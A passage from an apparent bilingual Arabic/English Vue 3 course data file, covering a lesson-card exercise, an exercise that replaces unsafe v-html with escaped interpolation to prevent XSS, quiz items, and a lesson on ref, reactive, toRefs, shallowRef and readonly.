}>();

const isDone = ref(false);

function toggleComplete(): void {
  isDone.value = !isDone.value;
  emit("completed", { title, done: isDone.value });
}
</script>

<template>
  <article class="lesson-card" :class="{ 'is-done': isDone }">
    <h3>{{ title }}</h3>
    <p class="duration">{{ duration }}</p>
    <button type="button" @click="toggleComplete">
      {{ isDone ? "Mark Incomplete" : "Mark Complete" }}
    </button>
  </article>
</template>

<style scoped>
.lesson-card {
  border: 1px solid #d1d5db;
  border-radius: 0.75rem;
  padding: 1rem;
}

.lesson-card.is-done {
  border-color: #16a34a;
  background-color: #f0fdf4;
}

.duration {
  color: #4b5563;
  font-size: 0.875rem;
}
</style>`,
          explanation: {
            ar: "يجمع الحل بين وحدات الماكرو المدمجة (`defineProps` و`defineEmits`) مع تفكيك الخصائص التفاعلي والتهريب النصي الآمن والأنماط المعزولة.",
            en: "The solution combines built-in compiler macros (`defineProps`, `defineEmits`), Reactive Props Destructure, safe text interpolation, and scoped styles.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: تدقيق وإصلاح ثغرة XSS وتنقية نقطة الدخول `main.ts`",
          en: "Exercise 2: Audit and fix an XSS bug and harden `main.ts`",
        },
        prompt: {
          ar: "لديك مكوّن يعرض سيرة ذاتية أدخلها الطالب باستخدام `<div v-html=\"studentBio\"></div>`. أعد كتابة المكوّن ليمنع ثغرة XSS ويُظهر اسم الطالب وسيرته بأمان مع ضبط `defineOptions({ name: 'StudentProfile' })`.",
          en: "A legacy component renders a student-submitted bio via `<div v-html=\"studentBio\"></div>`. Refactor the SFC to eliminate the XSS risk, display the student's name and bio safely, and declare an explicit component name via `defineOptions`.",
        },
        requirements: {
          ar: [
            "أزل `v-html` واستبدله بتضمين نصي آمن مع الحفاظ على فواصل الأسطر باستخدام CSS `white-space: pre-line`.",
            "استخدم `defineOptions({ name: 'StudentProfile' })`.",
            "عرّف الخصائص `fullName` و`studentBio` بأنواع TypeScript واضحة.",
          ],
          en: [
            "Remove `v-html` and replace it with escaped text interpolation while preserving line breaks via CSS `white-space: pre-line`.",
            "Set `defineOptions({ name: 'StudentProfile' })`.",
            "Type `fullName` and `studentBio` strictly with TypeScript.",
          ],
        },
        hint: {
          ar: "الخاصية `white-space: pre-line` في CSS تعرض الأسطر الجديدة داخل النص العادي بأمان دون الحاجة لإدراج وسوم `<br>` عبر `v-html`.",
          en: "CSS `white-space: pre-line` preserves line breaks in plain escaped text without needing `<br>` injection via `v-html`.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
defineOptions({
  name: "StudentProfile",
});

interface Props {
  fullName: string;
  studentBio: string;
}

const { fullName, studentBio } = defineProps<Props>();
</script>

<template>
  <section class="profile-card">
    <h2>{{ fullName }}</h2>
    <p class="bio">{{ studentBio }}</p>
  </section>
</template>

<style scoped>
.profile-card {
  padding: 1rem;
  border: 1px solid #e2e8f0;
  border-radius: 0.75rem;
}

.bio {
  white-space: pre-line;
  line-height: 1.6;
}
</style>`,
          explanation: {
            ar: "التضمين `{{ studentBio }}` يُبطل أي وسوم HTML أو أحداث JavaScript محقونة، بينما تحفظ `white-space: pre-line` تنسيق الفقرات بأمان كامل.",
            en: "Mustache interpolation neutralizes injected HTML tags and event handlers, while `white-space: pre-line` safely preserves multi-line formatting.",
          },
        },
      },
    ],
    takeawaysAr: [
      "ينطلق تطبيق Vue 3 عبر `createApp(App).mount('#app')` ببيئة نسخة معزولة تدعم الإضافات ومعالجة الأخطاء المركزية.",
      "يجمع ملف المكوّن الواحد (SFC) بين `<script setup lang=\"ts\">` و`<template>` و`<style scoped>` لتحقيق تماسك عالٍ وتغليف للأنماط.",
      "وحدات الماكرو مثل `defineProps` و`defineEmits` و`defineOptions` تُصرَّف وقت البناء ولا تُستورد في وقت التشغيل.",
      "يحقق مُصرّف Vue 3 أداءً عاليًا عبر Static Hoisting وPatch Flags لتجنب مقارنة الأجزاء الثابتة من شجرة DOM الافتراضية.",
      "تجنّب `v-html` مع أي بيانات غير موثوقة واعتمد على `{{ }}` كحاجز افتراضي ضد XSS.",
    ],
    takeawaysEn: [
      "A Vue 3 app boots via `createApp(App).mount('#app')`, creating an isolated instance for plugins and error handling.",
      "Single-File Components (SFCs) colocate `<script setup lang=\"ts\">`, `<template>`, and `<style scoped>` with automatic CSS scoping.",
      "Compiler macros (`defineProps`, `defineEmits`, `defineOptions`) are build-time transforms that require no runtime import.",
      "Vue 3's compiler pairs Static Hoisting with Patch Flags so runtime updates skip static subtrees.",
      "Never pass untrusted input to `v-html`; rely on auto-escaped `{{ }}` interpolation to prevent XSS.",
    ],
    glossary: [
      {
        term: "Single-File Component (SFC)",
        definition: {
          ar: "ملف بامتداد `.vue` يجمع منطق المكوّن وقالب HTML وتنسيقات CSS المعزولة في وحدة واحدة تُصرَّف وقت البناء.",
          en: "A `.vue` file encapsulating a component's script logic, HTML template, and scoped styles into one build-time compiled unit.",
        },
      },
      {
        term: "Compiler Macro",
        definition: {
          ar: "دالة خاصة متاحة داخل `<script setup>` (مثل `defineProps`) يعالجها المُصرّف وقت البناء ويستبدلها بشيفرة قياسية دون استيراد.",
          en: "A special syntax helper inside `<script setup>` (such as `defineProps`) transformed away by the SFC compiler at build time without runtime imports.",
        },
      },
      {
        term: "Patch Flag",
        definition: {
          ar: "علامة بتّية يولّدها مُصرّف Vue 3 على العقد الافتراضية الديناميكية لتوجيه وقت التشغيل نحو الخاصية المتغيّرة فقط.",
          en: "A compile-time bitmask attached to dynamic VNodes telling Vue's runtime renderer exactly which binding (text, class, props) needs diffing.",
        },
      },
      {
        term: "Static Hoisting",
        definition: {
          ar: "تحسين يرفع العقد الثابتة خارج دالة التصيير كي لا يُعاد إنشاؤها أو مقارنتها عند كل تحديث للحالة.",
          en: "A compiler optimization that lifts static VNodes outside the render function so they are allocated once and skipped during updates.",
        },
      },
      {
        term: "Scoped CSS (`<style scoped>`)",
        definition: {
          ar: "آلية تضيف سمة بيانات فريدة (`data-v-*`) لعناصر المكوّن ومحددات أنماطه لمنع تداخل CSS بين المكوّنات.",
          en: "A PostCSS-powered SFC transform that appends a unique `data-v-*` attribute to a component's elements and selectors to isolate styles.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { ref } from "vue";

defineOptions({
  name: "CourseWelcomeCard",
});

interface Props {
  courseTitle?: string;
  instructorNote?: string;
}

const {
  courseTitle = "Vue 3 & TypeScript Foundations",
  instructorNote = "Never pass untrusted input into v-html; mustache interpolation escapes HTML automatically.",
} = defineProps<Props>();

const emit = defineEmits<{
  start: [courseTitle: string];
}>();

const started = ref(false);

function handleStart(): void {
  started.value = true;
  emit("start", courseTitle);
}
</script>

<template>
  <section class="welcome-card">
    <h1 class="heading">{{ courseTitle }}</h1>
    <p class="note">{{ instructorNote }}</p>
    <button type="button" class="start-btn" :disabled="started" @click="handleStart">
      {{ started ? "Lesson In Progress" : "Start Learning" }}
    </button>
  </section>
</template>

<style scoped>
.welcome-card {
  max-width: 32rem;
  padding: 1.25rem;
  border: 1px solid #cbd5e1;
  border-radius: 0.75rem;
}

.heading {
  font-size: 1.25rem;
  margin-bottom: 0.5rem;
}

.note {
  color: #334155;
  margin-bottom: 1rem;
}

.start-btn {
  padding: 0.5rem 1rem;
  border-radius: 0.5rem;
  cursor: pointer;
}
</style>`,
    quiz: [
      {
        questionAr:
          "ما الفائدة الأساسية من استخدام `<script setup lang=\"ts\">` مقارنةً بدالة `setup()` التقليدية في Vue 3؟",
        questionEn:
          "What is the primary advantage of `<script setup lang=\"ts\">` over a manual `setup()` function in Vue 3?",
        optionsAr: [
          "يعطّل نظام التفاعلية لتسريع التحميل الأولي",
          "يكشف المتغيّرات والدوال والمكوّنات المستوردة على المستوى الأعلى تلقائيًا للقالب مع دعم أفضل للمُصرّف وTypeScript",
          "يسمح بكتابة شيفرة الخادم داخل المتصفح مباشرةً",
          "يلغي الحاجة إلى ملف `index.html` ونقطة الدخول `createApp`",
        ],
        optionsEn: [
          "It disables the reactivity system to speed up initial load",
          "It automatically exposes top-level bindings, functions, and imported components to the template with better compiler and TypeScript ergonomics",
          "It executes server-side database queries directly in the browser",
          "It removes the need for `index.html` and `createApp`",
        ],
        answer: 1,
        explanationAr:
          "`<script setup>` صيغة تُصرَّف وقت البناء تختصر كائن `return` وتتيح وحدات ماكرو مثل `defineProps` مع استنتاج أنواع دقيق.",
        explanationEn:
          "`<script setup>` is compile-time sugar that eliminates boilerplate `return` objects and unlocks typed compiler macros like `defineProps`.",
      },
      {
        questionAr:
          "كيف يسرّع مُصرّف Vue 3 تحديثات شجرة DOM الافتراضية باستخدام Patch Flags؟",
        questionEn:
          "How does the Vue 3 compiler accelerate Virtual DOM updates using Patch Flags?",
        optionsAr: [
          "بإزالة DOM الافتراضي كليًا وإعادة تحميل الصفحة عند كل تغيير",
          "بإرفاق أعلام بتّية بالعقد الديناميكية حتى يفحص وقت التشغيل الخصائص المتغيّرة فقط ويتجاهل الثابتة",
          "بتحويل كل ملفات `.vue` إلى صور ثابتة",
          "بتخزين نسخة من قاعدة البيانات داخل كل عقدة VNode",
        ],
        optionsEn: [
          "By removing the Virtual DOM entirely and reloading the page on every state change",
          "By tagging dynamic VNodes with bitmasks so the runtime diffs only dynamic bindings and skips static content",
          "By compiling every `.vue` file into static image sprites",
          "By caching database tables inside each VNode",
        ],
        answer: 1,
        explanationAr:
          "تُعلم Patch Flags محرّك التصيير بالجزء الديناميكي الدقيق (مثل النص أو الصنف) في العقدة، مما يتفادى المقارنة الشاملة لجميع السمات والأبناء الثابتين.",
        explanationEn:
          "Patch Flags tell the runtime renderer the exact dynamic aspect (text, class, props) of a VNode, avoiding full-tree attribute and static-subtree diffing.",
      },
      {
        questionAr:
          "أيّ من العبارات التالية صحيحة حول وحدات الماكرو مثل `defineProps` و`defineEmits` داخل `<script setup>`؟",
        questionEn:
          "Which statement is accurate regarding compiler macros like `defineProps` and `defineEmits` inside `<script setup>`?",
        optionsAr: [
          "يجب استيرادها صراحةً من `'vue/macros'` وإلا فشل التطبيق",
          "لا تُستورد وتُستدعى على المستوى الأعلى لأن المُصرّف يحوّلها وقت البناء",
          "يمكن استدعاؤها داخل `setTimeout` لتعريف الخصائص متأخرًا",
          "لا تعمل إلا عند تعطيل TypeScript",
        ],
        optionsEn: [
          "They must be explicitly imported from `'vue/macros'` or the app crashes",
          "They require no import and must be called at the top level because the SFC compiler transforms them at build time",
          "They can be called inside `setTimeout` to lazily declare props",
          "They only work when TypeScript is disabled",
        ],
        answer: 1,
        explanationAr:
          "وحدات الماكرو توجيهات للمُصرّف وليست دوال وقت تشغيل، لذا تُكتب على المستوى الأعلى دون استيراد.",
        explanationEn:
          "Compiler macros are build-time directives rather than runtime functions, so they must appear at the top level without imports.",
      },
      {
        questionAr:
          "لماذا يُعدّ تمرير نص أدخله مستخدم غير موثوق مباشرةً إلى `v-html` خطأً أمنيًا جسيمًا؟",
        questionEn:
          "Why is passing untrusted user input directly into `v-html` a severe security vulnerability?",
        optionsAr: [
          "لأنه يبطئ عملية Static Hoisting فقط دون أي أثر أمني",
          "لأنه يحوّل النص إلى JSON غير صالح",
          "لأنه يدرج النص كـ HTML خام عبر `innerHTML` دون تهريب، مما يمكّن هجمات XSS وتنفيذ JavaScript خبيث",
          "لأنه يمنع عمل `<style scoped>` في كامل التطبيق",
        ],
        optionsEn: [
          "Because it merely slows down Static Hoisting with no security impact",
          "Because it converts text into malformed JSON",
          "Because it injects raw unescaped HTML via `innerHTML`, enabling XSS attacks and arbitrary script execution",
          "Because it disables `<style scoped>` across the entire application",
        ],
        answer: 2,
        explanationAr:
          "بخلاف `{{ }}` التي تهرب المحارف الخاصة تلقائيًا، يفسّر المتصفح ناتج `v-html` كشيفرة HTML حقيقية قد تتضمن معالجات أحداث خبيثة.",
        explanationEn:
          "Unlike `{{ }}` which escapes HTML entities, `v-html` parses raw markup in the browser, allowing malicious inline event handlers or tags to execute.",
      },
    ],
  },
  {
    slug: "vue-reactivity-ref-reactive",
    titleAr: "نظام التفاعلية و`ref` مقابل `reactive`",
    titleEn: "Reactivity fundamentals: `ref()` vs `reactive()`",
    summaryAr:
      "فهم آلية التفاعلية في Vue 3 القائمة على JavaScript `Proxy` وتتبع التبعيات (`track` و`trigger`)، والفرق الجوهري بين `ref()` و`reactive()`، وقاعدة `.value` في الشيفرة مقابل فك التغليف التلقائي في القالب، ومزالق إعادة الإسناد والتفكيك في `reactive()`، واستخدام `toRefs()` و`shallowRef()` و`readonly()` لبناء حدود حالة دفاعية وآمنة.",
    summaryEn:
      "Understanding Vue 3's ES `Proxy`-based reactivity engine (`track` and `trigger`), comparing `ref()` and `reactive()`, mastering `.value` in scripts vs automatic unwrapping in templates, avoiding reassignment and destructuring pitfalls with `reactive()`, and using `toRefs()`, `shallowRef()`, and `readonly()` for performance and defensive state boundaries.",
    duration: "105 دقيقة",
    source: "https://vuejs.org/guide/essentials/reactivity-fundamentals.html",
    prerequisitesAr: [
      "إتمام درس بنية المكوّن الواحد (`SFC`) و`<script setup lang=\"ts\">`.",
      "فهم كائنات JavaScript والمراجع (References) والتفكيك (Destructuring) و`Proxy` بصورة مبدئية.",
    ],
    prerequisitesEn: [
      "Completion of the SFC and `<script setup lang=\"ts\">` lesson.",
      "Familiarity with JavaScript objects, references, destructuring, and basic `Proxy` concepts.",
    ],
    objectivesAr: [
      "تفسير كيفية تتبّع التبعيات وتشغيل التحديثات في Vue 3 عبر JavaScript `Proxy` ودالتي `track` و`trigger`.",
      "الاختيار الواعي بين `ref()` و`reactive()` مع فهم قواعد `.value` وفك التغليف التلقائي في القوالب والكائنات.",
      "تشخيص وحل مشكلات فقدان التفاعلية الناتجة عن إعادة إسناد كائن `reactive` أو تفكيك خصائصه باستخدام `toRefs()`.",
      "تحسين أداء الهياكل الكبيرة باستخدام `shallowRef()` وتطبيق حدود حالة محمية للقراءة فقط عبر `readonly()`.",
    ],
    objectivesEn: [
      "Explain how Vue 3 tracks reactive dependencies and dispatches updates using ES `Proxy` (`track` and `trigger`).",
      "Choose deliberately between `ref()` and `reactive()` while applying `.value` and template auto-unwrapping rules accurately.",
      "Diagnose and fix reactivity loss from reassigning or destructuring `reactive()` objects using `toRefs()`.",
      "Optimize large data structures with `shallowRef()` and enforce defensive read-only state boundaries with `readonly()`.",
    ],
    explanationAr: [
      "جوهر Vue 3 هو نظام تفاعلية دقيق التتبع (Fine-Grained Reactivity) يراقب تلقائيًا القيم التي يقرؤها المكوّن ويعيد تحديث الأجزاء المتأثرة فقط عند تغيّرها. على عكس Vue 2 التي اعتمدت على `Object.defineProperty` وكانت تعجز عن رصد إضافة خصائص جديدة أو تغييرات فهارس المصفوفات بسهولة، يعتمد Vue 3 على كائن **`Proxy`** القياسي في ES6 لاعتراض عمليات القراءة (`get`) والكتابة (`set`) والحذف (`deleteProperty`) بشفافية تامة.",
      "عند تنفيذ تأثير تفاعلي (مثل دالة تصيير القالب أو `computed` أو `watchEffect`) وقراءة خاصية داخل وكيل `Proxy`، يستدعي Vue دالة التتبع الداخلية `track()` لتسجيل هذا التأثير كمشترك (Subscriber) في تلك الخاصية. وعند تعديل الخاصية لاحقًا، يستدعي الفخ `set` دالة `trigger()` التي تُشعر المشتركين المسجّلين فقط. وفي **Vue 3.5**، أُعيدت هيكلة تتبع التبعيات داخليًا باستخدام قوائم مترابطة مزدوجة بإصدارات (Version-Counted Doubly-Linked Lists)، مما خفّض استهلاك الذاكرة بأكثر من النصف وسرّع التعامل مع المصفوفات التفاعلية الضخمة.",
      "توفّر Vue 3 واجهتين أساسيتين لإنشاء الحالة التفاعلية: **`ref()`** وهي الخيار الموصى به افتراضيًا لأنها تقبل أي نوع بيانات (أرقام، نصوص، قيم منطقية، كائنات، مصفوفات) وتحتفظ بالتفاعلية عند إعادة إسناد `.value` بالكامل أو تمريرها بين الدوال؛ و**`reactive()`** التي تغلّف الكائنات والمصفوفات والمجموعات (`Map` و`Set`) مباشرةً بـ `Proxy` دون `.value`، لكنها تفرض قيودًا مهمة على إعادة الإسناد والتفكيك.",
      "في التطبيقات الجامعية والإنتاجية الكبيرة، لا يكفي جعل كل شيء تفاعليًا بعمق؛ بل تحتاج أحيانًا إلى تقليل تكلفة التتبع العميق عبر **`shallowRef()`** (مثلاً لبيانات خرائط أو رسوم بيانية ضخمة)، وتحتاج أمنيًا وهندسيًا إلى حماية الحالة المشتركة من التعديل العشوائي عبر تغليفها بـ **`readonly()`** قبل تصديرها من الدوال القابلة لإعادة الاستخدام (Composables) حتى تبقى التغييرات محصورة ضمن دوال متحكَّم بها.",
    ],
    explanationEn: [
      "At the heart of Vue 3 is a fine-grained reactivity system that automatically tracks which reactive values a render or computation reads and re-runs only the affected subscribers when those values change. Unlike Vue 2's `Object.defineProperty` approach, Vue 3 builds on native ES6 **`Proxy`**, transparently intercepting property reads (`get`), mutations (`set`), and deletions (`deleteProperty`)—including newly added keys and array mutations.",
      "When an active reactive effect (such as a component render function, `computed`, or `watchEffect`) reads a proxied property, the `get` trap invokes `track()` to record the dependency. When that property is later written to, the `set` trap invokes `trigger()` to schedule only dependent effects. In **Vue 3.5**, this dependency graph was refactored to a version-counted doubly-linked list structure, cutting reactivity memory overhead dramatically and accelerating large reactive arrays.",
      "Vue exposes two primary APIs for declaring reactive state: **`ref()`**—the recommended default—which works with any value type (primitives, objects, arrays) and stays reactive when replaced or passed across functions via its `.value` container; and **`reactive()`**, which wraps an object or collection (`Map`/`Set`) directly in a `Proxy` without `.value`, at the cost of reassignment and destructuring caveats.",
      "Real-world architectures also require controlling both performance and mutation boundaries. **`shallowRef()`** avoids deep recursive proxying for large immutable snapshots or third-party class instances, while **`readonly()`** wraps reactive state in an immutable proxy so composables and shared stores expose read-only state alongside explicit, validated mutation methods.",
    ],
    sections: [
      {
        title: {
          ar: "كيف يعمل `Proxy` وتتبع التبعيات (`track` و`trigger`)؟",
          en: "How ES `Proxy` dependency tracking (`track` & `trigger`) works",
        },
        paragraphs: {
          ar: [
            "القيم الأولية في JavaScript مثل `number` و`string` تُمرَّر بالقيمة (By Value)، ولا يمكن لـ JavaScript اعتراض إعادة إسناد متغيّر محلي عادي مثل `let count = 0; count = 1`. لذلك تعتمد Vue على كائن مغلِّف يمتلك خاصية `.value` (في `ref`) أو كائن `Proxy` (في `reactive`) بحيث تمر كل قراءة أو كتابة عبر دوال اعتراض (Traps).",
            "في اللحظة التي يقرأ فيها قالب المكوّن `state.count`، يُسجَّل القالب كمُعتَمِد على المفتاح `'count'` في الكائن الأصلي. وحين تتغيّر القيمة عبر `state.count++`، تتحقق Vue أولًا من اختلاف القيمة الجديدة عبر `Object.is()`، ثم تضع تحديث المكوّن في طابور Microtask لتجميع التغييرات المتعددة في تحديث DOM واحد فقط.",
          ],
          en: [
            "JavaScript primitives (`number`, `string`, `boolean`) are passed by value, and JavaScript offers no hook to intercept plain local variable reassignment (`let count = 0; count = 1`). Vue solves this by wrapping primitives inside a getter/setter object (`.value` in `ref`) and wrapping objects in an ES `Proxy` whose traps intercept reads and writes.",
            "When a component render reads `state.count`, Vue records that render effect as a subscriber of the `'count'` key. Later, when `state.count++` runs, Vue checks whether the value actually changed via `Object.is()` and queues the component update in a microtask flush so multiple synchronous mutations batch into a single DOM patch.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// نموذج ذهني مفاهيمي لتفاعلية Proxy في Vue 3 (مبسط)
let activeEffect: (() => void) | null = null;
const subscribers = new Map<string | symbol, Set<() => void>>();

function createReactive<T extends Record<string, unknown>>(target: T): T {
  return new Proxy(target, {
    get(obj, key, receiver) {
      if (activeEffect) {
        let deps = subscribers.get(key);
        if (!deps) {
          deps = new Set();
          subscribers.set(key, deps);
        }
        deps.add(activeEffect); // track()
      }
      return Reflect.get(obj, key, receiver);
    },
    set(obj, key, value, receiver) {
      const oldVal = Reflect.get(obj, key, receiver);
      const result = Reflect.set(obj, key, value, receiver);
      if (!Object.is(oldVal, value)) {
        subscribers.get(key)?.forEach((fn) => fn()); // trigger()
      }
      return result;
    },
  });
}

const counter = createReactive({ count: 0 });
activeEffect = () => console.log("UI re-rendered with count:", counter.count);
activeEffect();
activeEffect = null;

counter.count = 1; // يطلق الأثر المتتبع تلقائيًا`,
          explanation: {
            ar: "يوضح النموذج المبسط كيف يعترض `Proxy` القراءة لتسجيل المشترك (`track`) ويعترض الكتابة لتشغيل المشتركين المتأثرين فقط (`trigger`) عند تغيّر القيمة فعليًا.",
            en: "This simplified model shows how `Proxy` traps intercept reads to register subscribers (`track`) and writes to notify affected subscribers (`trigger`) only when values change.",
          },
          expectedOutput:
            "UI re-rendered with count: 0\nUI re-rendered with count: 1",
        },
      },
      {
        title: {
          ar: "`ref()` مقابل `reactive()` وقاعدة `.value` وفك التغليف التلقائي",
          en: "`ref()` vs `reactive()`, `.value` rules, and template auto-unwrapping",
        },
        paragraphs: {
          ar: [
            "يوصي توثيق Vue 3 الرسمي باعتماد **`ref()`** كخيار أساسي لتعريف الحالة التفاعلية. داخل `<script setup>` تصل إلى القيمة وتعدّلها عبر `.value` (مثل `score.value += 10`). أما داخل `<template>`، فتفكّ Vue تغليف أي `ref` معرّف على المستوى الأعلى تلقائيًا، فتكتب `{{ score }}` بدل `{{ score.value }}`.",
            "انتبه إلى حالة دقيقة في القوالب: فك التغليف التلقائي في القالب ينطبق على `ref` الموجود على المستوى الأعلى مباشرةً؛ أما إذا كان الـ `ref` خاصية داخل كائن عادي غير تفاعلي مثل `const obj = { id: ref(1) }`، فإن `{{ obj.id + 1 }}` لن تفك التغليف تلقائيًا بل ستتعامل مع كائن الـ `ref` نفسه (`[object Object]1`) إلا إذا كان التعبير النهائي هو `{{ obj.id }}` فقط أو فُكّك على المستوى الأعلى (`const { id } = obj`). وبالمثل، لا يُفك تغليف الـ `ref` تلقائيًا عند تخزينه داخل مصفوفة `reactive([ref(1)])` أو `Map`.",
          ],
          en: [
            "Official Vue 3 guidance recommends **`ref()`** as the default primitive for reactive state. Inside `<script setup>`, you read and mutate it via `.value` (e.g., `score.value += 10`). Inside `<template>`, top-level refs are automatically unwrapped, allowing you to write `{{ score }}` instead of `{{ score.value }}`.",
            "Watch one subtle edge case: template auto-unwrapping applies automatically to top-level refs. If a `ref` is nested inside a plain non-reactive object (`const obj = { id: ref(1) }`), `{{ obj.id + 1 }}` does NOT unwrap `id` and evaluates to `\"[object Object]1\"` unless you destructure `const { id } = obj` at the top level. Likewise, refs stored inside a reactive array (`reactive([ref(1)])`) or `Map` are NOT auto-unwrapped and still require `.value`.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { reactive, ref } from "vue";

interface UserProfile {
  name: string;
  credits: number;
}

// افتراضي موصى: ref() يعالج البدائيات وكائنات قابلة للاستبدال
const count = ref<number>(0);
const profile = ref<UserProfile>({ name: "Amina", credits: 12 });

// reactive() يغلّف كائنًا مباشرة (لا .value لازمة على الخصائص)
const filters = reactive({
  search: "",
  onlyPublished: true,
});

function resetProfile(): void {
  // استبدال .value يحفظ التفاعلية بنظافة!
  profile.value = { name: "Guest", credits: 0 };
  count.value = 0;
}
</script>

<template>
  <div>
    <!-- يُفك تلقائيًا في القالب: لا .value لازمة -->
    <p>{{ profile.name }} — Credits: {{ profile.credits }} (Clicks: {{ count }})</p>
    <p>Filter active: {{ filters.onlyPublished }}</p>
    <button type="button" @click="count++">Increment</button>
    <button type="button" @click="resetProfile">Reset</button>
  </div>
</template>`,
          explanation: {
            ar: "يمكن استبدال كائن `profile.value` بالكامل دون فقدان التفاعلية، بينما تُفكّ `count` و`profile` تلقائيًا في `<template>`.",
            en: "Replacing `profile.value` keeps full reactivity intact, and both `count` and `profile` auto-unwrap inside `<template>`.",
          },
          expectedOutput:
            "Displays 'Amina — Credits: 12 (Clicks: 0)'; clicking Increment updates Clicks, and clicking Reset swaps the profile object reactively to 'Guest — Credits: 0 (Clicks: 0)'.",
        },
        table: {
          title: {
            ar: "مقارنة تقنية بين `ref()` و`reactive()`",
            en: "Technical comparison: `ref()` vs `reactive()`",
          },
          headers: {
            ar: ["المعيار", "`ref()`", "`reactive()`"],
            en: ["Criterion", "`ref()`", "`reactive()`"],
          },
          rows: [
            {
              cellsAr: [
                "الأنواع المدعومة",
                "جميع الأنواع (الأولية والكائنات والمصفوفات)",
                "الكائنات والمصفوفات والمجموعات (`Map`/`Set`) فقط",
              ],
              cellsEn: [
                "Supported value types",
                "Any type (primitives, objects, arrays, collections)",
                "Objects, arrays, and collections (`Map`/`Set`) only",
              ],
            },
            {
              cellsAr: [
                "الوصول داخل `<script>`",
                "يتطلب `.value` (واضح عند قراءة الشيفرة)",
                "وصول مباشر للخصائص دون `.value`",
              ],
              cellsEn: [
                "Access in `<script>`",
                "Requires `.value` (makes reactive reads explicit)",
                "Direct property access without `.value`",
              ],
            },
            {
              cellsAr: [
                "استبدال القيمة بالكامل",
                "آمن عبر `state.value = newObj`",
                "يكسر التفاعلية عند إعادة إسناد المتغيّر",
              ],
              cellsEn: [
                "Full replacement",
                "Safe via `state.value = newObj`",
                "Breaks reactivity if reassigned (`state = reactive(...)`)",
              ],
            },
            {
              cellsAr: [
                "التفكيك وتمرير الخاصية لدالة",
                "يحافظ على التفاعلية عند تمرير كائن الـ `ref`",
                "يفقد التفاعلية للخصائص الأولية ما لم يُستخدم `toRefs()`",
              ],
              cellsEn: [
                "Destructuring / passing props",
                "Preserves reactivity when passing the ref object",
                "Loses reactivity on primitive properties unless using `toRefs()`",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "مزالق `reactive()` وكيف تحلّها `toRefs()` و`toRef()`",
          en: "`reactive()` reassignment & destructuring pitfalls and `toRefs()`",
        },
        paragraphs: {
          ar: [
            "يرتبط تتبع التفاعلية في Vue بوصولك إلى الخصائص عبر كائن الـ `Proxy` نفسه. لذلك، إذا كتبت `let state = reactive({ count: 0 }); state = reactive({ count: 1 });` فإن القالب أو المراقبات التي كانت مرتبطة بالمرجع الأول لن تعلم أبدًا بالمرجع الجديد لأن رابط التفاعلية انقطع.",
            "المأزق الثاني الأكثر شيوعًا هو تفكيك خاصية أولية من كائن `reactive`: كتابة `let { count } = state` تنسخ الرقم `0` إلى متغيّر محلي منفصل تمامًا عن الـ `Proxy`. لحل ذلك عند إرجاع حالة من Composable أو تفكيك كائن تفاعلي، نستخدم **`toRefs(state)`** التي تحوّل كل خاصية في الكائن إلى `ref` مرتبط ثنائي الاتجاه بالخاصية الأصلية داخل الـ `Proxy`، بحيث يُبقي تعديل أحدهما الآخر متزامنًا.",
          ],
          en: [
            "Vue's reactivity tracking relies on accessing properties through the original `Proxy` reference. If you reassign a `reactive()` variable (`let state = reactive({ count: 0 }); state = reactive({ count: 1 });`), every template binding or watcher subscribed to the first proxy loses its connection to the new object.",
            "The second common pitfall is destructuring primitive fields out of a `reactive()` object: `let { count } = state` copies the plain number `0` into an untracked local variable. Whenever you need to destructure or return properties from a `reactive()` object (for instance, from a composable), wrap it with **`toRefs(state)`**—each resulting property becomes a `ref` synced two-way with its source property on the reactive object.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `import { reactive, toRefs, type Ref } from "vue";

interface PaginationState {
  page: number;
  pageSize: number;
  total: number;
}

export function usePagination(initialTotal: number): {
  page: Ref<number>;
  pageSize: Ref<number>;
  total: Ref<number>;
  nextPage: () => void;
} {
  const state = reactive<PaginationState>({
    page: 1,
    pageSize: 20,
    total: initialTotal,
  });

  function nextPage(): void {
    const maxPage = Math.max(1, Math.ceil(state.total / state.pageSize));
    if (state.page < maxPage) {
      state.page += 1;
    }
  }

  // toRefs يحوّل كل خاصية تفاعلية لـRef متزامن
  // فيستطيع المنادون التفكيك بأمان: const { page, nextPage } = usePagination(100)
  return {
    ...toRefs(state),
    nextPage,
  };
}`,
          explanation: {
            ar: "تُحوّل `toRefs(state)` الخصائص `page` و`pageSize` و`total` إلى `Ref` مترابطة مع `state`، مما يتيح للمستدعي تفكيكها دون فقدان التفاعلية.",
            en: "`toRefs(state)` turns `page`, `pageSize`, and `total` into linked refs so consumers can destructure them without disconnecting from `state`.",
          },
          expectedOutput:
            "Calling `nextPage()` mutates `state.page` and reactively updates the destructured `page.value` from 1 to 2.",
        },
      },
      {
        title: {
          ar: "الأداء والحدود الدفاعية: `shallowRef()` و`readonly()`",
          en: "Performance and defensive state boundaries: `shallowRef()` and `readonly()`",
        },
        paragraphs: {
          ar: [
            "عندما تخزّن `ref()` كائنًا كبيرًا (مثل مصفوفة تضم 20,000 سجل غير قابل للتعديل أو نسخة من مكتبة خرائط أو رسوم Canvas)، تقوم Vue بتحويل كل مستوى داخلي منه إلى `Proxy` تفاعلي عميق. لتجنّب هذه التكلفة عند عدم الحاجة لمراقبة الحقول الداخلية، استخدم **`shallowRef()`** التي تتبّع فقط استبدال `.value` نفسها (`dataset.value = nextDataset`)؛ وإذا عدّلت خاصية داخلية استثنائيًا يمكنك إشعار Vue يدويًا عبر `triggerRef()`.",
            "أما على صعيد الموثوقية والأمان المعماري (Defensive Boundaries)، فعند مشاركة حالة بين مكوّنات متعددة عبر Composable أو وحدة حالة، فإن تصدير `ref` أو `reactive` قابل للتعديل مباشرةً يسمح لأي مكوّن مستهلِك بكتابة قيم غير صالحة أو تجاوز قواعد التحقق والترخيص. تغليف الحالة المصدَّرة بـ **`readonly()`** يفرض تدفقًا أحادي الاتجاه (Unidirectional Data Flow): يقرأ المستهلِك الحالة بتفاعلية كاملة، بينما لا تتم التعديلات إلا عبر دوال معتمدة ومحقَّقة.",
          ],
          en: [
